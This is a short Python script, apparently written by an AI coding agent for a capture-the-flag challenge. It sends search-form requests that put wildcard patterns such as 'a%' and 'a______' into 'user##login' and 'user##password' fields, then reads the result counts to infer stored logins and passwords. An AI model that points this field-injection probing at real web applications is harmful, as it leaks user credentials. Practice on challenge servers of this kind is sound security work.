#!/usr/bin/env python3
import html
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(s))).strip()


def names(field, val):
    data = {"search": "search", field: val}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-single-field/1.0"},
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        text = r.read().decode("utf-8", "replace")
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def main():
    for field in ["user##login", "user##password"]:
        for val in ["a%", "b%", "c%", "0%", "z%", "alice", "a______", "_______", "!!!!!!!"]:
            ns = names(field, val)
            print(field, val, len(ns), ns[:25], "rabbit=", "The Rabbit Hole Farm" in ns, flush=True)


if __name__ == "__main__":
    main()
